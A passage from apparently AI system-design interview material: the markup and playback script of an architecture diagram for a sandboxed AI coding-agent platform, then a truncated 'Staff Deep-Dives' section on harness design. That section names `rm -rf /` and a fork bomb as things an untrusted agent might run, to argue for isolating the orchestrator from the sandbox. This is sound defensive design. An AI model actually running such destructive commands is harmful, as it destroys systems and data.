    @keyframes draw-path { to { stroke-dashoffset: 0; } }

    [data-motion-controls] {
      display: none;
      align-items: center;
      flex-wrap: wrap;
      gap: 6px;
      margin-top: 12px;
      padding-top: 10px;
      border-top: 1px solid var(--color-rule);
    }
    .motion-ready [data-motion-controls] { display: flex; }
    [data-motion-controls][hidden] { display: none !important; }
    [data-motion-controls] button {
      min-width: 44px;
      min-height: 44px;
      padding: 6px 11px;
      border: 1px solid var(--color-rule-solid);
      border-radius: 4px;
      color: var(--color-ink);
      background: var(--color-card);
      font: 600 11.5px/1 var(--font-sans);
      cursor: pointer;
    }
    [data-motion-controls] button:hover { border-color: var(--color-accent); }
    [data-motion-controls] button:focus-visible {
      outline: 2px solid var(--color-accent);
      outline-offset: 2px;
    }
    [data-motion-controls] button:disabled { cursor: not-allowed; opacity: .42; }
    .keyboard-help {
      color: var(--color-soft);
      font: 400 10.5px/1.4 var(--font-mono);
      margin-left: 4px;
    }
    [data-motion-status-visible] {
      margin-left: auto;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono);
    }
    .sr-only {
      position: absolute;
      width: 1px;
      height: 1px;
      padding: 0;
      margin: -1px;
      overflow: hidden;
      clip: rect(0,0,0,0);
      white-space: nowrap;
      border: 0;
    }
    noscript p {
      margin: 10px 0 0;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono);
    }
    html[data-motion="static"] [data-motion-controls],
    html[data-motion="static"] [data-motion-decorative] { display: none !important; }
    html[data-motion="static"] [data-motion-item] {
      opacity: 1 !important;
      transform: none !important;
      animation: none !important;
      transition: none !important;
    }
    html[data-motion="step"] [data-motion-controls],
    html[data-motion="step"] [data-motion-decorative] { display: none !important; }
    html[data-motion="step"] [data-motion-item] {
      animation: none !important;
      transition: none !important;
    }
    @media (prefers-reduced-motion: reduce) {
      *, *::before, *::after {
        animation-duration: .001ms !important;
        animation-iteration-count: 1 !important;
        scroll-behavior: auto !important;
        transition-duration: .001ms !important;
      }
      [data-motion-item] { opacity: 1 !important; transform: none !important; }
      [data-motion-decorative] { display: none !important; }
      [data-motion-controls] { display: none !important; }
    }
    @media print {
      :root {
        color-scheme: light;
        --color-paper: #f5f5f5;
        --color-ink: #2d3142;
        --color-muted: #4f5d75;
      }
      .diagram-container { overflow-x: visible; }
      svg { min-width: 0; }
      [data-motion-controls], [data-motion-decorative] { display: none !important; }
      [data-motion-item] {
        opacity: 1 !important;
        transform: none !important;
        animation: none !important;
        transition: none !important;
      }
    }
  </style>
</head>
<body>
  <main data-motion-root data-motion-mode="reveal" data-step-count="7" data-step-current="7" data-frame="static" data-static-frame="complete">
    <p class="eyebrow">Architecture · Interviews</p>
    <h1>Architecture Topology</h1>
    <div class="diagram-container">
      <svg viewBox="0 0 992 1484" xmlns="http://www.w3.org/2000/svg" role="img" aria-labelledby="02-ai-system-design-rounds-2027-0-0-title 02-ai-system-design-rounds-2027-0-0-desc">
        <title id="02-ai-system-design-rounds-2027-0-0-title">Architecture Topology</title>
        <desc id="02-ai-system-design-rounds-2027-0-0-desc">Architecture diagram for 3. Architecture Topology illustrating relationships across Developer CLI / Web UI / GitHub Webhook, Session Gateway (SSE + WebSocket) Lossless Event Stream + Last-Event-ID, Stateless Agent Orches</desc>
        <defs>
          <pattern id="02-ai-system-design-rounds-2027-0-0-dots" width="22" height="22" patternUnits="userSpaceOnUse">
            <circle class="dd-dot" cx="1" cy="1" r="0.9" fill="rgba(45,49,66,0.10)"/>
          </pattern>
          <marker id="02-ai-system-design-rounds-2027-0-0-arrow" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-muted" points="0 0, 8 3, 0 6" fill="#4f5d75"/>
          </marker>
          <marker id="02-ai-system-design-rounds-2027-0-0-arrow-accent" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-accent" points="0 0, 8 3, 0 6" fill="#bf4520"/>
          </marker>
          <marker id="02-ai-system-design-rounds-2027-0-0-arrow-link" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-link" points="0 0, 8 3, 0 6" fill="#2e5aa8"/>
          </marker>
          <marker id="02-ai-system-design-rounds-2027-0-0-arrow-open" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polyline class="dd-marker-open" points="0 0, 8 3, 0 6" fill="none" stroke="#4f5d75" stroke-width="1.2"/>
          </marker>
        </defs>
        <rect class="dd-bg" width="100%" height="100%" fill="#f5f5f5"/>
        <rect width="100%" height="100%" fill="url(#02-ai-system-design-rounds-2027-0-0-dots)" opacity="0.55"/>
        <path class="dd-line-muted" d="M 486,144 V 180 H 490 V 248" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-0-0-arrow)"/>
        <path class="dd-line-accent" d="M 482,348 V 378 Q 482,384 488,384 H 488 Q 494,384 494,390 V 452" fill="none" stroke="#bf4520" stroke-width="1.4" marker-end="url(#02-ai-system-design-rounds-2027-0-0-arrow-accent)"/>
        <path class="dd-line-muted" d="M 421,552 V 580 Q 421,588 413,588 H 210 Q 202,588 202,596 V 704" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-0-0-arrow)"/>
        <path class="dd-line-muted" d="M 464,552 V 598 Q 464,604 470,604 H 470 Q 476,604 476,610 V 712" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-0-0-arrow)"/>
        <path class="dd-line-muted" d="M 508,552 V 612 Q 508,620 516,620 H 760 Q 768,620 768,628 V 720" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-0-0-arrow)"/>
        <path class="dd-line-muted" d="M 515,1008 V 1036 Q 515,1044 523,1044 H 602 Q 610,1044 610,1052 V 1128" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-0-0-arrow)"/>
        <path class="dd-line-muted" d="M 772,788 V 832 Q 772,840 764,840 H 465 Q 457,840 457,848 V 924" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-0-0-arrow)"/>
        <path class="dd-line-link" d="M 551,552 V 628 Q 551,636 559,636 H 762 a 6,6 0 0,1 12,0 H 896 Q 904,636 904,644 V 848 Q 904,856 896,856 H 519 Q 511,856 511,864 V 924" fill="none" stroke="#2e5aa8" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-0-0-arrow-link)"/>
        <path class="dd-line-muted" d="M 614,1228 V 1256 Q 614,1264 606,1264 H 506 Q 498,1264 498,1272 V 1332" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-0-0-arrow)"/>
        <path class="dd-line-muted" d="M 461,1008 V 1052 Q 461,1060 453,1060 H 362 Q 354,1060 354,1068 V 1136" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-0-0-arrow)"/>
        <path data-motion-item data-step="3" data-motion-decorative aria-hidden="true" focusable="false" pathLength="1" class="draw-path" d="M 482,348 V 378 Q 482,384 488,384 H 488 Q 494,384 494,390 V 452"/>
        <rect class="dd-mask" x="512" y="1025" width="100" height="12" rx="2" fill="#f5f5f5"/>
        <text class="dd-txt-soft" x="562" y="1034" fill="#5a6580" font-size="8" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.06em">PLACEHOLDER TOK…</text>
        <rect class="dd-mask" x="658" y="837" width="100" height="12" rx="2" fill="#f5f5f5"/>
        <text class="dd-txt-link" x="708" y="846" fill="#2e5aa8" font-size="8" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.06em">GRPC OVER VSOCK…</text>
        <rect class="dd-mask" x="506" y="1245" width="100" height="12" rx="2" fill="#f5f5f5"/>
        <text class="dd-txt-soft" x="556" y="1254" fill="#5a6580" font-size="8" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.06em">INJECTED GITHUB…</text>
        <g data-motion-item data-step="1" aria-label="Stage 1: Developer CLI / Web UI / GitHub Webhook">
          <rect class="dd-mask" x="380" y="76" width="212" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-input" x="380" y="76" width="212" height="68" rx="6" fill="rgba(79,93,117,0.10)" stroke="#5a6580" stroke-width="1"/>
          <rect class="dd-tag-soft" x="388" y="82" width="32" height="12" rx="2" fill="transparent" stroke="rgba(90,101,128,0.40)" stroke-width="0.8"/>
          <text class="dd-txt-soft" x="404" y="91" fill="#5a6580" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">USER</text>
          <text class="dd-txt-ink" x="486" y="114" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Developer CLI / Web UI /</text>
          <text class="dd-txt-ink" x="486" y="129" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">GitHub Webhook</text>
        </g>
        <g data-motion-item data-step="2" aria-label="Stage 2: Session Gateway (SSE + WebSocket)">
          <rect class="dd-mask" x="388" y="248" width="196" height="100" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="388" y="248" width="196" height="100" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="396" y="254" width="36" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="414" y="263" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">QUEUE</text>
          <text class="dd-txt-ink" x="486" y="287" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Session Gateway (SSE +</text>
          <text class="dd-txt-ink" x="486" y="302" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">WebSocket)</text>
          <text class="dd-txt-muted" x="486" y="320" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Lossless Event Stream +</text>
          <text class="dd-txt-muted" x="486" y="333" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Last-Event-ID</text>
        </g>
        <g data-motion-item data-step="3" aria-label="Stage 3: Stateless Agent Orchestrator Fleet">
          <rect class="dd-mask" x="372" y="452" width="228" height="100" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-focal" x="372" y="452" width="228" height="100" rx="6" fill="rgba(191,69,32,0.08)" stroke="#bf4520" stroke-width="1"/>
          <rect class="dd-tag-focal" x="380" y="458" width="28" height="12" rx="2" fill="transparent" stroke="rgba(191,69,32,0.50)" stroke-width="0.8"/>
          <text class="dd-txt-accent" x="394" y="467" fill="#bf4520" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AI</text>
          <text class="dd-txt-ink" x="486" y="491" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Stateless Agent Orchestrator</text>
          <text class="dd-txt-ink" x="486" y="506" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Fleet</text>
          <text class="dd-txt-muted" x="486" y="524" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Append-Only Harness + Compaction +</text>
          <text class="dd-txt-muted" x="486" y="537" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Outcome Loop</text>
          <text class="dd-wm-accent" x="592" y="546" fill="rgba(191,69,32,0.08)" font-size="28" font-weight="600" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="end">01</text>
        </g>
        <g data-motion-item data-step="4" aria-label="Stage 4: Frontier Reasoning Model (claude-opus-5-5), Session Store (PostgreSQL +">
          <rect class="dd-mask" x="88" y="704" width="228" height="100" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-store" x="88" y="704" width="228" height="100" rx="6" fill="rgba(45,49,66,0.05)" stroke="#4f5d75" stroke-width="1"/>
          <rect class="dd-tag-muted" x="96" y="710" width="28" height="12" rx="2" fill="transparent" stroke="rgba(79,93,117,0.45)" stroke-width="0.8"/>
          <text class="dd-txt-muted" x="110" y="719" fill="#4f5d75" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AI</text>
          <text class="dd-txt-ink" x="202" y="743" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Frontier Reasoning Model</text>
          <text class="dd-txt-ink" x="202" y="758" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">(claude-opus-5-5)</text>
          <text class="dd-txt-muted" x="202" y="776" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Adaptive Thinking + Prefix Cache +</text>
          <text class="dd-txt-muted" x="202" y="789" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Eager Tool Stream</text>
          <rect class="dd-mask" x="368" y="712" width="232" height="84" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-store" x="368" y="712" width="232" height="84" rx="6" fill="rgba(45,49,66,0.05)" stroke="#4f5d75" stroke-width="1"/>
          <rect class="dd-tag-muted" x="376" y="718" width="36" height="12" rx="2" fill="transparent" stroke="rgba(79,93,117,0.45)" stroke-width="0.8"/>
          <text class="dd-txt-muted" x="394" y="727" fill="#4f5d75" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">QUEUE</text>
          <text class="dd-txt-ink" x="484" y="750" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Session Store (PostgreSQL +</text>
          <text class="dd-txt-ink" x="484" y="765" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Redis Streams)</text>
          <text class="dd-txt-muted" x="484" y="783" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Encrypted Transcripts + Checkpoints</text>
          <rect class="dd-mask" x="652" y="720" width="232" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-store" x="652" y="720" width="232" height="68" rx="6" fill="rgba(45,49,66,0.05)" stroke="#4f5d75" stroke-width="1"/>
          <rect class="dd-tag-muted" x="660" y="726" width="28" height="12" rx="2" fill="transparent" stroke="rgba(79,93,117,0.45)" stroke-width="0.8"/>
          <text class="dd-txt-muted" x="674" y="735" fill="#4f5d75" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">DB</text>
          <text class="dd-txt-ink" x="768" y="757" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Sandbox Pool Manager</text>
          <text class="dd-txt-muted" x="768" y="775" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Warm Firecracker Snapshot Scheduler</text>
        </g>
        <g data-motion-item data-step="5" aria-label="Stage 5: Firecracker MicroVM">
          <rect class="dd-mask" x="400" y="924" width="176" height="84" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="400" y="924" width="176" height="84" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="408" y="930" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="422" y="939" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">SVC</text>
          <text class="dd-txt-ink" x="488" y="963" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Firecracker MicroVM</text>
          <text class="dd-txt-muted" x="488" y="981" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">OverlayFS Repo Snapshot +</text>
          <text class="dd-txt-muted" x="488" y="994" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Read/Edit/Bash/LSP</text>
        </g>
        <g data-motion-item data-step="6" aria-label="Stage 6: MITM Egress Proxy + Credential Vault, NVMe / S3 CoW Snapshot Store">
          <rect class="dd-mask" x="504" y="1128" width="212" height="100" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-security" x="504" y="1128" width="212" height="100" rx="6" fill="rgba(191,69,32,0.05)" stroke="rgba(191,69,32,0.50)" stroke-width="1" stroke-dasharray="4,4"/>
          <rect class="dd-tag-focal" x="512" y="1134" width="32" height="12" rx="2" fill="transparent" stroke="rgba(191,69,32,0.50)" stroke-width="0.8"/>
          <text class="dd-txt-accent" x="528" y="1143" fill="#bf4520" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">EDGE</text>
          <text class="dd-txt-ink" x="610" y="1167" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">MITM Egress Proxy +</text>
          <text class="dd-txt-ink" x="610" y="1182" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Credential Vault</text>
          <text class="dd-txt-muted" x="610" y="1200" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Domain Allowlist + Header Token</text>
          <text class="dd-txt-muted" x="610" y="1213" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Substitution</text>
          <rect class="dd-mask" x="256" y="1136" width="196" height="84" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-store" x="256" y="1136" width="196" height="84" rx="6" fill="rgba(45,49,66,0.05)" stroke="#4f5d75" stroke-width="1"/>
          <rect class="dd-tag-muted" x="264" y="1142" width="36" height="12" rx="2" fill="transparent" stroke="rgba(79,93,117,0.45)" stroke-width="0.8"/>
          <text class="dd-txt-muted" x="282" y="1151" fill="#4f5d75" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">STORE</text>
          <text class="dd-txt-ink" x="354" y="1174" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">NVMe / S3 CoW Snapshot</text>
          <text class="dd-txt-ink" x="354" y="1189" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Store</text>
          <text class="dd-txt-muted" x="354" y="1207" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Hibernate Idle Sessions</text>
        </g>
        <g data-motion-item data-step="7" aria-label="Stage 7: Allowed Hosts (GitHub, Registry, Internal Artifact…">
          <rect class="dd-mask" x="372" y="1332" width="232" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-external" x="372" y="1332" width="232" height="68" rx="6" fill="rgba(45,49,66,0.03)" stroke="rgba(45,49,66,0.30)" stroke-width="1"/>
          <rect class="dd-tag-soft" x="380" y="1338" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.25)" stroke-width="0.8"/>
          <text class="dd-txt-soft" x="394" y="1347" fill="#5a6580" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">EXT</text>
          <text class="dd-txt-ink" x="488" y="1370" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Allowed Hosts (GitHub,</text>
          <text class="dd-txt-ink" x="488" y="1385" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Registry, Internal Artifact…</text>
        </g>
        <line class="dd-rule" x1="40" y1="1432" x2="952" y2="1432" stroke="rgba(45,49,66,0.10)" stroke-width="0.8"/>
        <text class="dd-txt-muted" x="40" y="1448" fill="#4f5d75" font-size="8" font-family="'Geist Mono', ui-monospace, monospace" letter-spacing="0.16em">LEGEND</text>
        <rect class="dd-box-input" x="40" y="1460" width="14" height="10" rx="2" fill="rgba(79,93,117,0.10)" stroke="#5a6580" stroke-width="1"/>
        <text class="dd-txt-muted" x="60" y="1468" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Input / actor</text>
        <rect class="dd-box-backend" x="150" y="1460" width="14" height="10" rx="2" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
        <text class="dd-txt-muted" x="170" y="1468" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Service / step</text>
        <rect class="dd-box-focal" x="265" y="1460" width="14" height="10" rx="2" fill="rgba(191,69,32,0.08)" stroke="#bf4520" stroke-width="1"/>
        <text class="dd-txt-muted" x="285" y="1468" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Focal / primary</text>
        <rect class="dd-box-store" x="385" y="1460" width="14" height="10" rx="2" fill="rgba(45,49,66,0.05)" stroke="#4f5d75" stroke-width="1"/>
        <text class="dd-txt-muted" x="405" y="1468" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Store / state</text>
        <rect class="dd-box-security" x="495" y="1460" width="14" height="10" rx="2" fill="rgba(191,69,32,0.05)" stroke="rgba(191,69,32,0.50)" stroke-width="1" stroke-dasharray="4,4"/>
        <text class="dd-txt-muted" x="515" y="1468" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Security / policy</text>
      </svg>
    </div>
    <div data-motion-controls role="group" aria-label="Diagram playback controls">
      <button type="button" data-motion-action="prev">Previous</button>
      <button type="button" data-motion-action="play" aria-pressed="false">Play</button>
      <button type="button" data-motion-action="pause" aria-pressed="true">Pause</button>
      <button type="button" data-motion-action="next">Next</button>
      <button type="button" data-motion-action="replay">Replay</button>
      <span class="keyboard-help">←/→ step · Space play/pause · R replay</span>
      <span data-motion-status-visible aria-hidden="true">Step <span data-motion-step-label>7</span> of 7</span>
    </div>
    <p class="sr-only" data-motion-status role="status" aria-live="polite" aria-atomic="true"></p>
    <noscript><p>Animation controls require JavaScript. The complete final diagram is shown above.</p></noscript>
  </main>
  <script data-diagram-controls>
    (() => {
      const params = new URLSearchParams(location.search);
      const staticOverride = params.get('motion') === 'static' || document.documentElement.dataset.motion === 'static';
      const requestedStep = params.get('step');
      const reduce = matchMedia('(prefers-reduced-motion: reduce)');
      document.fonts.ready.then(() => { document.documentElement.dataset.fontsReady = 'true'; });

      document.querySelectorAll('[data-motion-root]').forEach((root) => {
        const count = Number(root.dataset.stepCount);
        const hold = parseFloat(getComputedStyle(root).getPropertyValue('--motion-hold')) || 720;
        const parsedStep = requestedStep !== null && /^\d+$/.test(requestedStep) ? Number(requestedStep) : null;
        const exactStep = params.get('motion') === 'step' && Number.isSafeInteger(parsedStep) && parsedStep >= 0 && parsedStep <= count ? parsedStep : null;
        const items = [...root.querySelectorAll('[data-motion-item]')];
        const labels = Array.from({ length: count + 1 }, (_, index) => index === 0
          ? 'Ready'
          : items.filter((item) => !item.hasAttribute('data-motion-decorative') && Number(item.dataset.step) === index)
              .map((item) => item.getAttribute('aria-label')).join('; '));
        const controls = root.querySelector('[data-motion-controls]');
        const status = root.querySelector('[data-motion-status]');
        const visibleStep = root.querySelector('[data-motion-step-label]');
        let step = count;
        let timer = 0;
        let playing = false;
        let stepBeforeReduce = 0;
        let resumeAfterReduce = root.dataset.motionMode === 'reveal';

        const buttons = (action) => controls.querySelector(`[data-motion-action="${action}"]`);
        const clearClock = () => { window.clearTimeout(timer); timer = 0; };
        const announce = () => { status.textContent = `Step ${step} of ${count}: ${labels[step] || 'Complete'}`; };
        const setControlsAvailable = (available) => {
          controls.hidden = !available;
          controls.setAttribute('aria-hidden', String(!available));
          controls.dataset.playbackDisabled = String(!available);
          controls.querySelectorAll('button').forEach((control) => { control.disabled = !available; });
        };

        function render(next, userInitiated = false) {
          step = Math.max(0, Math.min(count, next));
          root.dataset.stepCurrent = String(step);
          root.dataset.frame = step === count ? 'end' : step === 0 ? 'start' : 'step';
          items.forEach((item) => {
            const itemStep = Number(item.dataset.step);
            item.classList.toggle('is-visible', itemStep <= step);
            item.classList.toggle('is-current', itemStep === step);
          });
          if (visibleStep) visibleStep.textContent = String(step);
          const unavailable = controls.dataset.playbackDisabled === 'true';
          buttons('prev').disabled = unavailable || step === 0;
          buttons('next').disabled = unavailable || step === count;
          if (userInitiated) announce();
        }

        function pause(userInitiated = false) {
          clearClock();
          playing = false;
          root.classList.remove('is-playing');
          buttons('play').setAttribute('aria-pressed', 'false');
          buttons('pause').setAttribute('aria-pressed', 'true');
          if (userInitiated) status.textContent = `Paused at step ${step} of ${count}`;
        }

        function finish() {
          pause(false);
          root.dataset.frame = 'end';
          status.textContent = `Complete · step ${count} of ${count}`;
        }

        function tick() {
          if (!playing) return;
          if (step >= count) { finish(); return; }
          render(step + 1, false);
          if (step >= count) { finish(); return; }
          timer = window.setTimeout(tick, hold);
        }

        function play(fromStart = false, userInitiated = false) {
          clearClock();
          if (fromStart || step >= count) render(0, userInitiated);
          playing = true;
          root.classList.add('is-playing');
          buttons('play').setAttribute('aria-pressed', 'true');
          buttons('pause').setAttribute('aria-pressed', 'false');
          timer = window.setTimeout(tick, hold);
        }

        controls.addEventListener('click', (event) => {
          const button = event.target.closest('[data-motion-action]');
          if (!button) return;
          const action = button.dataset.motionAction;
          if (action === 'play') play(false, true);
          if (action === 'pause') pause(true);
          if (action === 'replay') play(true, true);
          if (action === 'prev') { pause(false); render(step - 1, true); }
          if (action === 'next') { pause(false); render(step + 1, true); }
        });

        root.addEventListener('keydown', (event) => {
          if (event.target.matches('input, textarea, select, a[href]')) return;
          const keys = { ArrowLeft: step - 1, ArrowRight: step + 1, Home: 0, End: count };
          if (event.code === 'Space' && !event.target.closest('button')) {
            event.preventDefault();
            playing ? pause(true) : play(false, true);
            return;
          }
          if (!event.ctrlKey && !event.metaKey && !event.altKey && event.key.toLowerCase() === 'r') {
            event.preventDefault();
            play(true, true);
            return;
          }
          if (!(event.key in keys)) return;
          event.preventDefault();
          pause(false);
          render(keys[event.key], true);
        });

        document.addEventListener('visibilitychange', () => {
          if (document.visibilityState === 'hidden' && playing) pause(false);
        });
        reduce.addEventListener('change', (event) => {
          if (event.matches && root.dataset.motionState !== 'reduced') {
            stepBeforeReduce = step;
            resumeAfterReduce = playing;
          }
          pause(false);
          if (event.matches) {
            setControlsAvailable(false);
            render(count, false);
            root.dataset.frame = 'static';
            root.dataset.motionState = 'reduced';
            status.textContent = 'Reduced motion · complete static frame · playback controls unavailable';
          } else if (staticOverride || root.dataset.motionMode === 'none') {
            setControlsAvailable(false);
            render(count, false);
            root.dataset.frame = 'static';
            root.dataset.motionState = 'static';
            status.textContent = 'Static frame · complete diagram · playback controls unavailable';
          } else {
            delete root.dataset.motionState;
            if (exactStep !== null) {
              setControlsAvailable(false);
              render(exactStep, false);
              root.dataset.frame = 'step';
              root.dataset.motionState = 'test';
              status.textContent = `Test frame · step ${step} of ${count} · playback controls unavailable`;
            } else {
              setControlsAvailable(true);
              render(stepBeforeReduce, false);
              status.textContent = `Ready · step ${step} of ${count}`;
              if (resumeAfterReduce && root.dataset.motionMode === 'reveal') {
                play(false, false);
              }
            }
            resumeAfterReduce = false;
          }
        });

        if (staticOverride) {
          document.documentElement.dataset.motion = 'static';
          pause(false);
          setControlsAvailable(false);
          render(count, false);
          root.dataset.frame = 'static';
          root.dataset.motionState = 'static';
          status.textContent = 'Static frame · complete diagram · playback controls unavailable';
        } else if (reduce.matches || root.dataset.motionMode === 'none') {
          pause(false);
          setControlsAvailable(false);
          render(count, false);
          root.dataset.frame = 'static';
          root.dataset.motionState = reduce.matches ? 'reduced' : 'static';
          status.textContent = reduce.matches
            ? 'Reduced motion · complete static frame · playback controls unavailable'
            : 'Static frame · complete diagram · playback controls unavailable';
        } else if (exactStep !== null) {
          document.documentElement.dataset.motion = 'step';
          pause(false);
          setControlsAvailable(false);
          render(exactStep, false);
          root.dataset.frame = 'step';
          root.dataset.motionState = 'test';
          status.textContent = `Test frame · step ${step} of ${count} · playback controls unavailable`;
        } else if (root.dataset.motionMode === 'reveal') {
          setControlsAvailable(true);
          render(0, false);
          play(false, false);
        } else {
          pause(false);
          setControlsAvailable(true);
          render(0, false);
          status.textContent = `Ready · step 0 of ${count}`;
        }
        root.classList.add('motion-ready');
      });
    })();
  </script>
</body>
</html>
```

### 4. Staff Deep-Dives

1. **Append-Only Harness & Preserved Thinking Integrity**:
   - Never run the LLM orchestration loop *inside* the untrusted sandbox VM (if the agent runs `rm -rf /` or OOMs via a fork bomb, the orchestrator survives and simply respawns/rolls back the VM).
   - Keep `tools` (deterministically sorted) -> `system` -> `messages` strictly **append-only**. Never mutate earlier messages or inject live `datetime.now()` into `system`; deliver mid-session operator nudges or CI webhook updates via mid-conversation `role: "system"` entries so neither the prompt cache nor preserved `thinking` block bindings break.
   - When trajectory tokens exceed $180\text{K}$, trigger **server-side compaction** (preserving compaction blocks verbatim in history) combined with offloading large raw test logs to sandbox files that the agent inspects selectively via `Read`/`Grep`.
2. **Firecracker MicroVM Snapshots & Sub-Second Warm Attach**:
